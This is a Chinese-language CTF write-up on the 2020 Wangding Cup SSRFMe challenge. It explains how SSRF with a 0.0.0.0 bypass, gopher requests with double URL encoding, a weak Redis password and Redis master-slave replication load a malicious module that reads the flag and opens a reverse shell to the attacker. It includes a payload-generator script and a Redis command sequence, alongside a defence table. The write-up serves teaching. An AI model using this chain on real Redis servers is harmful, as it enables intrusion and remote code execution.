# 【复盘】网鼎杯 2020 玄武组 SSRFMe：SSRF + Redis 主从复制 RCE 组合拳

> 来源：FreeBuf 一篇经典 CTF WriteUp 学习笔记（https://www.freebuf.com/articles/web/293030.html）
> 关键词：SSRF / Gopher / Redis 主从复制 / 弱口令 / 双重 URL 编码 / 模块加载 RCE

## 一、题目在讲什么

题目网站提供一个「帮你访问任意 URL」的功能（类似在线代理）。该功能存在 **SSRF 漏洞**，攻击者可以借服务器的手去访问内网 Redis，最后通过「Redis 主从复制 + 恶意模块加载」拿到服务器 shell。

一句话版本：**攻击者只访问了一个网页，就通过服务器自己干翻了服务器。**

## 二、攻击链全景图

```
攻击机(Kali)                    靶机服务器                     靶机内网
    │                              │                              │
    │ 1. /?url=http://0.0.0.0/hint.php → 服务器发起请求 → 拿到Redis密码(root)
    │ 2. 利用gopher协议 → 服务器伪装成Redis客户端，向内网Redis发送命令
    │                              │                              │
    │                              │ 3. slaveof 攻击机 21000      │
    │  ←—— 主从复制：恶意文件exp.so被"同步"到靶机Redis ─────────────┤
    │                              │ 4. module load ./exp.so       │
    │                              │ 5. system.exec "cat /flag"    │
    │                              │ 6. system.rev (反弹shell)     │
```

## 三、知识点逐个击破

### 1. SSRF（服务端请求伪造）

**概念**：服务器有「帮你请求别的网址」的功能，但没做严格校验，攻击者可以让服务器去请求它自己不该访问的地方（内网、本机）。

**类比**：你让快递员（服务器）去送东西（发起请求），但快递员不看地址，你写「送到我自己家」，他就真的去敲自己家门了。

**本题绕过**：`check_inner_ip()` 本意拦截内网地址（如 `127.0.0.1`），但 `0.0.0.0` 在 Linux 上代表「本机所有地址」，等同于访问 `127.0.0.1`。函数没拦这个写法 → **黑名单绕过经典思路：找同一目标的不同写法**。

### 2. Redis

- 内存数据库，默认端口 **6379**，纯文本协议，来一行命令执行一行。
- 本题密码是 `root`（弱口令）。很多 Redis 甚至未授权（无密码），更危险。

### 3. Gopher 协议（全题最值得学的点）

**历史**：1991 年明尼苏达大学发明，比 WWW 还早，RFC 1436。被 HTTP 淘汰，但所有现代 HTTP 库仍支持。

**URL 结构**：

```
gopher://<主机>:<端口>/<类型字符><要发送的数据>
```

核心机制：**类型字符之后的内容会被原封不动按原始字节发到目标端口**。SSRF 本来只能让服务器「读网页」，gopher 让服务器替攻击者往任意端口发任意 TCP 数据 = 内网 TCP 遥控器。

**为什么配 Redis**：Redis 支持「内联命令」——不用握手，文本命令 + `\r\n` 结尾即可执行。gopher 是「发射后不管」的一次性发送，Redis 这种「来一行执行一行」的服务是绝配（对比 MySQL 需要二进制握手，FTP 需要先收 banner）。

**编码拆解**（初学者最容易懵的部分）：

```
原始字节：auth root\r\nconfig set dir /tmp/\r\nquit\r\n
第1层URL编码：auth%20root%0d%0aconfig%20set%20dir%20/tmp/%0d%0aquit
第2层URL编码：auth%2520root%250d%250a...（绕过过滤器）
```

双重编码的原因：数据流有两次解码（框架解码一次 + gopher 客户端发送前解码一次），过滤器只解一次就会漏掉危险字符。**编码层级差是绕过 WAF 最通用的思路**。

**Payload 生成脚本**：

```python
import urllib.parse

def gopher_redis(host, port, cmds, encode_times=2):
    raw = "\r\n".join(cmds) + "\r\n"
    data = urllib.parse.quote(raw)
    for _ in range(encode_times - 1):
        data = urllib.parse.quote(data, safe="")
    return f"gopher://{host}:{port}/_{data}"

print(gopher_redis("0.0.0.0", 6379, [
    "auth root", "config set dir /tmp/", "quit",
]))
```

**本地验证**（直观感受 gopher 就是「替你把字节发出去」）：

```bash
printf 'set hello world\r\nget hello\r\nquit\r\n' | nc 127.0.0.1 6379
curl "gopher://127.0.0.1:6379/_set%20hello%20world%0d%0aget%20hello%0d%0aquit%0d%0a"
```

### 4. Redis 主从复制 RCE（组合拳核心）

普通 Redis 命令无法执行系统命令，所以要两步：

**第一步：主从复制拖文件**
- `slaveof 主机 端口` 让本机变成攻击机 Redis 的从机，从机自动下载主机的数据文件。
- 攻击机把数据文件名设为 `exp.so`（恶意 so 库），靶机执行 `config set dbfilename exp.so` + `slaveof 攻击机 21000` → **靶机把攻击机上的 exp.so 当「数据备份」下载到 /tmp/**。
- 本质：把「同步数据」这个正常功能当成「任意文件传输通道」。

**第二步：加载恶意模块**
- Redis 4.0+ 支持 `module load xxx.so`。加载恶意模块后获得 `system.exec`（执行命令）和 `system.rev`（反弹 shell）两个自定义命令。
- 执行 `system.exec "cat /flag"` 拿 flag；`system.rev 攻击机 6666` 反弹交互 shell。

### 5. 逐步攻击流程表

| 步骤 | Redis 命令 | 目的 |
|------|-----------|------|
| 1 | `auth root` | 弱口令登录 |
| 2 | `config set dir /tmp/` | 备份落到可写目录 |
| 3 | `config set dbfilename exp.so` | 备份文件名改成恶意 so |
| 4 | `slaveof 攻击机IP 21000` | 主从复制拖下 exp.so |
| 5 | `module load ./exp.so` | 加载恶意模块 |
| 6 | `system.exec "cat /flag"` | 读取 flag |
| 7 | `slaveof NO ONE` + `config set dbfilename dump.rdb` | 善后：解除主从、恢复文件名 |

## 四、防御视角（面试/学习加分项）

| 薄弱点 | 正确做法 |
|--------|---------|
| SSRF 只做黑名单 IP 校验 | 白名单 + DNS 解析后校验，过滤 `0.0.0.0`/IPv6/重定向变体 |
| SSRF 能访问 gopher 协议 | 只允许 http/https，禁用 gopher、file 等协议 |
| Redis 弱口令 | 强密码、`bind` 仅内网、不暴露公网 |
| Redis 可加载模块/任意文件落盘 | 禁用 `module load`，限制 `config set dir/dbfilename`，降权运行 |

## 五、给初学者的学习建议

1. 按「SSRF → Redis 命令 → Gopher → 主从复制 → 模块加载」顺序逐个弄懂，这条链是经典中的经典。
2. 动手：buuoj 靶场可复现；也可本地 Docker 起 Redis 做 Gopher 实验。
3. 合法性：只打 CTF 靶场和自己搭的环境。

---

## 附：本次学习过程的实战笔记（MCP 落地踩坑）

在把这篇文章的复盘落地成「AI 写入语雀文档」的过程中踩的坑：

1. **语雀 OpenAPI 令牌是超级会员专享**（2022 年后策略）：免费用户改用网页端内部接口 + Cookie 认证——`GET /api/mine`、`GET /api/mine/books`、`GET /api/docs?book_id=...`、`POST /api/docs/{book_id}/docs`（创建）、`PUT /api/docs/{doc_id}`（更新）。
2. **Cookie 模式写操作要带 CSRF**：`yuque_ctoken` 同时作为 cookie 和 `X-CSRF-Token` 请求头，Content-Type 用表单而非 JSON。
3. **mcp 2.0.0 移除了 FastMCP**：`pip install mcp` 默认装 2.x 会报 `ModuleNotFoundError`，必须锁 `mcp>=1.2,<2`。
4. **Windows 下 spawn 进程用绝对路径**：MCP 配置里 command 填 python.exe 完整路径，否则 ENOENT。
5. Cookie 有效期约 2 周，过期后 F12 → Network 重新复制。
